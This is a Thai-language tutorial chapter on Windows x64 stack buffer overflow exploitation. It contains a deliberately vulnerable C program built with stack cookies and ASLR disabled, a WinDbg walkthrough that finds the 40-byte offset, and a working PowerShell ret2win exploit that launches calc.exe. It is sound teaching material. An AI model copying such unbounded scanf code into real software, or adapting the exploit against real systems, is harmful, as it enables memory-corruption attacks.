---
title: Stack Buffer Overflow
order: 10
draft: false
description: Buffer Overflow เจ้าเก่า แต่คราวนี้ย้ายบ้านมาอยู่บน Windows
cover: /images/pwnbook/windows/stack-based/stack-buffer-overflow/cover.png
downloads:
  - name: win-bof.zip
    url: /downloads/pwnbook/windows/win-bof.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
date: 2026-12-23
---

# บทนำ

บทที่แล้วเราได้เห็นกันไปแล้วนะครับว่า Windows มี "ของรอบ ๆ" อะไรที่ต่างจาก Linux บ้าง

ทีนี้ก็ถึงเวลาลงมือจริงกันแล้วครับ และ แน่นอนว่าช่องโหว่แรกที่เราจะเล่นกันก็คงหนีไม่พ้น **`Stack Buffer Overflow`** เจ้าเก่าของเรานั่นเอง 555

> [!NOTE]
> ถ้าใครยังไม่เคยอ่าน [Buffer Overflow](/pwnbook/userland/stack-based/buffer-overflow/) กับ [Return-to-win (ret2win)](/pwnbook/userland/stack-based/ret2win/) ของฝั่ง Linux แนะนำให้กลับไปอ่านก่อนนะครับ เพราะ idea ทั้งหมดเหมือนเดิมเลย \
> ส่วนเรื่อง `Calling Convention` กับ `Shadow Space` อยู่ใน [Introduction to Windows Binary Exploitation](/pwnbook/windows/fundamental/introduction-to-windows-binary-exploitation/) ครับ ^^

----
# โจทย์

ผมขอหยิบโจทย์หน้าตาเดียวกับบท `ret2win` มาใช้เลยครับ จะได้เทียบกันง่าย ๆ

```c {15}
// vuln.c
#define _CRT_SECURE_NO_WARNINGS
#include <stdio.h>
#include <windows.h>

void win() {
    puts("You win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

void vuln() {
    char buff[32];
    printf("name? ");
    scanf("%s", buff);
    printf("hello %s\n", buff);
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    vuln();
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi vuln.c /Fe:vuln.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

| Flag | ทำอะไร | ถ้าเป็น `gcc` |
|:---|:---|:---|
| `/GS-` | ปิด `Stack Cookie` | `-fno-stack-protector` |
| `/DYNAMICBASE:NO /FIXED` | ปิด `ASLR` ของตัว `.exe` | `-no-pie` |
| `/Od` | ปิด optimization | `-O0` |
| `/Zi` + `/DEBUG` | สร้างไฟล์ `.pdb` ให้ debugger เห็นชื่อ function | `-g` |

ตัว Program นี้มีช่องโหว่ `Buffer Overflow` จาก `scanf("%s")` ที่ไม่ได้กำหนดขนาดเหมือนเดิมเลยครับ `buff` มีที่แค่ 32 bytes แต่เราจะใส่ยาวเท่าไหร่ก็ได้

> [!TIP]
> บรรทัดแรก `_CRT_SECURE_NO_WARNINGS` มีไว้เพื่อบอก `MSVC` ว่า "รู้แล้วว่า `scanf` มันไม่ปลอดภัย ไม่ต้องเตือน" ครับ \
> เพราะปกติแล้ว compiler ของ Microsoft จะไม่ยอมให้เราใช้ function พวกนี้ง่าย ๆ และ จะบังคับให้ไปใช้ `scanf_s` แทน ~(ส่วน `gets` นี่โดนลบทิ้งไปแล้วเลย)~

# ใน Stack มีอะไร

ก่อนจะ overflow อะไร เราก็ต้องรู้ก่อนว่า Stack ของ `vuln` หน้าตาเป็นยังไงใช่ไหมครับ

![uf](/images/pwnbook/windows/stack-based/stack-buffer-overflow/windbg-uf.png "`uf vuln!vuln` ใน WinDbg")

- [1] `sub rsp,48h` จอง Stack ไว้ `0x48` bytes
- [2] `lea rdx,[rsp+20h]` ก่อน `call scanf` บอกเราว่า `buff` เริ่มที่ `rsp+0x20`
- [3] และ ตอนจบก็ `add rsp,48h` แล้ว `ret`

สังเกตไหมครับว่ามันไม่มี `push rbp` / `mov rbp, rsp` เหมือนฝั่ง Linux เลย

> [!IMPORTANT]
> `MSVC` บน x64 จะไม่ใช้ `rbp` เป็น `Base Pointer` ครับ มันอ้างอิงทุกอย่างจาก `rsp` ตรง ๆ เลย \
> เพราะฉะนั้นแล้วบน Stack ก็จะ **ไม่มี `Saved RBP`** คั่นอยู่ระหว่าง buffer กับ `Return Address` เหมือนที่เราคุ้นกัน

เพราะฉะนั้นแล้วหน้าตาของ Stack ก็จะเป็นประมาณนี้ครับ

```stack title="Stack ของ vuln()"
rsp+0x00 | Shadow Space (0x20) | เผื่อไว้ให้ printf / scanf
* rsp+0x20 | buff[32]
rsp+0x40 | (padding 8 bytes)
! rsp+0x48 | Return Address | กลับไปที่ main
```

ลองพิมพ์เล่นดูก่อนก็ได้ครับ ว่าต้องยาวแค่ไหนถึงจะล้นไปถึง `Return Address`

```memory
id: try-bof
title: ลองล้นเอง
input: buff[0:8] .. หลัง ret | พิมพ์อะไรก็ได้ หรือเลื่อนแถบ
size: 32
via: scanf
when: หลัง ret = 0x140001000 | `ret` gadget 1 ตัว แล้วตามด้วย `win` แบบนี้ `calc` เด้งแน่นอน #green
when: ret = 0x140001000 | กระโดดไป `win` ได้แล้ว แต่ Stack ไม่ align โปรแกรมจะพังก่อน `calc` เด้ง (เดี๋ยวมีอธิบายด้านล่าง) #gold
when: ret changed | `ret` ไม่ใช่ address เดิมแล้ว ตอน `ret` โปรแกรมจะ crash #red
when: length > 32 | ล้นออกจาก `buff` แล้ว แต่ยังไม่ถึง `ret` #gold
[Stack]
buff[0:8]   | 00 00 00 00 00 00 00 00
buff[8:16]  | 00 00 00 00 00 00 00 00
buff[16:24] | 00 00 00 00 00 00 00 00
buff[24:32] | 00 00 00 00 00 00 00 00
padding     | 00 00 00 00 00 00 00 00
ret         | 0x00000001400010a6 | กลับไปที่ main
หลัง ret     | 00 00 00 00 00 00 00 00 | Stack ของ main
```

## ลองใส่ input ปกติดูก่อน

แค่ทฤษฎีเฉย ๆ อาจจะไม่เห็นภาพ เรามาดูของจริงกันดีกว่าครับ

ผมเปิดโปรแกรมด้วย `WinDbg` แล้ววาง breakpoint ไว้ที่คำสั่ง `ret` ของ `vuln` (`bp vuln!vuln+0x37`) หลังจากนั้นก็ใส่ชื่อ `Nate` เข้าไป

![stack-normal](/images/pwnbook/windows/stack-based/stack-buffer-overflow/stack-normal.png "Stack ตอนที่ใส่ `Nate`")

ตอนที่หยุดที่ `ret` ตัว `rsp` จะชี้ไปที่ `Return Address` พอดีครับ เพราะฉะนั้นแล้ว `buff` ก็จะอยู่ที่ `rsp-0x28`

- `db rsp-28 L38` ที่ `0x14fe90` เราจะเห็น `4e 61 74 65` หรือ `Nate` ของเรานอนอยู่
- ถัดไปอีก `0x28` bytes ที่ `0x14feb8` คือ `a6 10 00 40 01 00 00 00` หรือ `0x1400010a6`
- `dps rsp L1` บอกเราว่ามันคือ `vuln!main+0x26` ก็คือบรรทัดถัดจาก `vuln();` ใน `main` นั่นเองครับ!

# Overflow!

ทีนี้ถ้าเราใส่ `A` 40 ตัว ตามด้วย `B` อีก 8 ตัวล่ะ ?

![crash](/images/pwnbook/windows/stack-based/stack-buffer-overflow/console-crash.png "ใส่ชื่อปกติ กับ ใส่ยาวเกิน")

โปรแกรมพิมพ์ `hello` ออกมาตามปกติ แล้วก็เงียบไปเลยครับ บน Windows มันจะไม่มีคำว่า `Segmentation fault` ขึ้นมาให้เห็นเหมือน Linux แต่ถ้าดูที่ `%errorlevel%` จะเห็น `-1073741819` หรือ `0xC0000005` ซึ่งก็คือ `Access Violation` ครับ

เรากลับไปดูใน `WinDbg` ที่ breakpoint เดิมกัน

![stack-overflow](/images/pwnbook/windows/stack-based/stack-buffer-overflow/stack-overflow.png "Stack ตอนที่ใส่ `A` x 40 + `B` x 8")

`A` ของเราล้นออกมาจาก `buff` ทับ padding ไปจนหมด และ `B` ทั้ง 8 ตัวก็ไปนอนทับ **`Return Address`** พอดีเป๊ะเลยครับ ส่วน call stack (`k`) ก็พังไปเรียบร้อย เพราะมันคิดว่าเราจะ return กลับไปที่ `0x4242424242424242`

แล้วถ้าปล่อยให้มันรันต่อ (`g`)

![av](/images/pwnbook/windows/stack-based/stack-buffer-overflow/windbg-av.png "`Access violation` ที่คำสั่ง `ret`")

> [!NOTE] ทำไม `rip` ไม่ได้กลายเป็น `0x4242424242424242` ล่ะ ?
> เพราะ `0x4242424242424242` ไม่ใช่ address ที่ใช้ได้จริงบน x64 ครับ (เรียกว่า `Non-canonical Address`) CPU เลยพังตั้งแต่คำสั่ง `ret` ก่อนที่ `rip` จะถูกเปลี่ยนซะอีก \
> แต่ไม่ต้องห่วงครับ แค่เห็นว่าพังที่ `ret` และ บนสุดของ Stack เป็นค่าของเรา ก็แปลว่าเราคุม `Return Address` ได้แล้ว

เพราะฉะนั้นแล้ว offset จาก `buff` ไปถึง `Return Address` ก็คือ `0x48 - 0x20 = 0x28` หรือ **`40` bytes** ครับ

> [!TIP]
> ถ้าเทียบกับบท `ret2win` ฝั่ง Linux ที่ `buff[32]` เหมือนกัน offset ก็ออกมา `40` เท่ากันเลยครับ \
> แต่ที่มาไม่เหมือนกันนะ ฝั่ง Linux คือ `32` (buff) + `8` (Saved RBP) ส่วนฝั่ง Windows คือ `32` (buff) + `8` (padding ให้ Stack align) เพราะฉะนั้นอย่าจำเป็นสูตรครับ ดูจาก Assembly เอาชัวร์ที่สุด

# ควบคุม Return Address

พอเขียนทับ `Return Address` ได้แล้ว ที่เหลือก็เหมือน `ret2win` เลยครับ คือเปลี่ยนมันให้ชี้ไปที่ `win`

address ของ `win` ถามจาก `WinDbg` ได้เลย

```text title="WinDbg"
0:000> x vuln!win
00000001`40001000 vuln!win (void)
```

ฝั่ง Linux เราจะใช้ `python` กับ `pwntools` กันใช่ไหมครับ แต่ Windows ที่เพิ่งลงใหม่ ๆ มันไม่มี `python` มาให้ ผมเลยขอใช้ `PowerShell` ที่มีติดเครื่องอยู่แล้วแทน

```powershell title="exploit.ps1"
$ret = 0x77,0x10,0x00,0x40,0x01,0x00,0x00,0x00   # 0x140001077: ret
$win = 0x00,0x10,0x00,0x40,0x01,0x00,0x00,0x00   # 0x140001000: win
[IO.File]::WriteAllBytes("C:\pwn\payload.bin", [byte[]]((,0x41*40) + $ret + $win + 0x0a))
```

```payload title="payload.bin"
mark: 40 = return address
into: try-bof
"A" * 40 | padding #dim
p64(0x140001077) | `ret` #gold
p64(0x140001000) | `win` #red
"\n" | ขึ้นบรรทัดใหม่
```

อย่าลืมเขียน address เป็น **little endian** เหมือนเดิมนะครับ

> [!WARNING] ทำไมต้องมี `ret` คั่นก่อน ?
> ตอนแรกผมใส่ address ของ `win` ไปตรง ๆ เลยครับ ผลคือ `You win!` ขึ้นมา แต่โปรแกรมพังใน `WinExec` ก่อนที่ `calc` จะเด้ง 😭
>
> สาเหตุคือ `Stack Alignment` ครับ Windows เองก็ต้องการให้ `rsp` หารด้วย 16 ลงตัวตอน `call` เหมือนกับ Linux เลย วิธีแก้ก็เหมือนเดิม คือเพิ่ม `ret` gadget เข้าไปอีกตัวนึง ผมหยิบ `ret` ท้ายฟังก์ชัน `vuln` ที่ `0x140001077` มาใช้ครับ

หลังจากนั้นก็ส่ง `payload.bin` เข้าไปเป็น input ได้เลย

![calc](/images/pwnbook/windows/stack-based/stack-buffer-overflow/win-calc.png "calc เด้งแล้ววว")

`You win!` พร้อมกับ `calc.exe` ที่เด้งขึ้นมาครับ ^^

เห็นไหมครับว่ามันแทบไม่ต่างกับฝั่ง Linux เลย หา offset, หา address แล้วก็เขียนทับ `Return Address` จบ

> [!CAUTION]
> แต่อย่าเพิ่งดีใจไปครับ 555 ที่มันง่ายขนาดนี้เพราะเราปิด mitigation ไปเกือบหมด \
> ถ้า compile แบบ default (`cl vuln.c`) แล้วส่ง payload เดิมเข้าไป โปรแกรมจะจบด้วย `0xC0000409` (`STATUS_STACK_BUFFER_OVERRUN`) เพราะ `/GS` จับได้ว่า `Stack Cookie` ถูกเขียนทับ และ address ของ `win` ก็จะถูกสุ่มโดย `ASLR` ด้วย

ไฟล์ทั้งหมดอยู่ใน `win-bof.zip` ด้านบนนะครับ ลองเอาไปเล่นกันดูได้เลย

ประมาณนี้ครับ! เดี๋ยวเรื่อง `/GS` กับ `ASLR` จะได้เจอกันในบทเรียนถัด ๆ ไปนะครับ 555
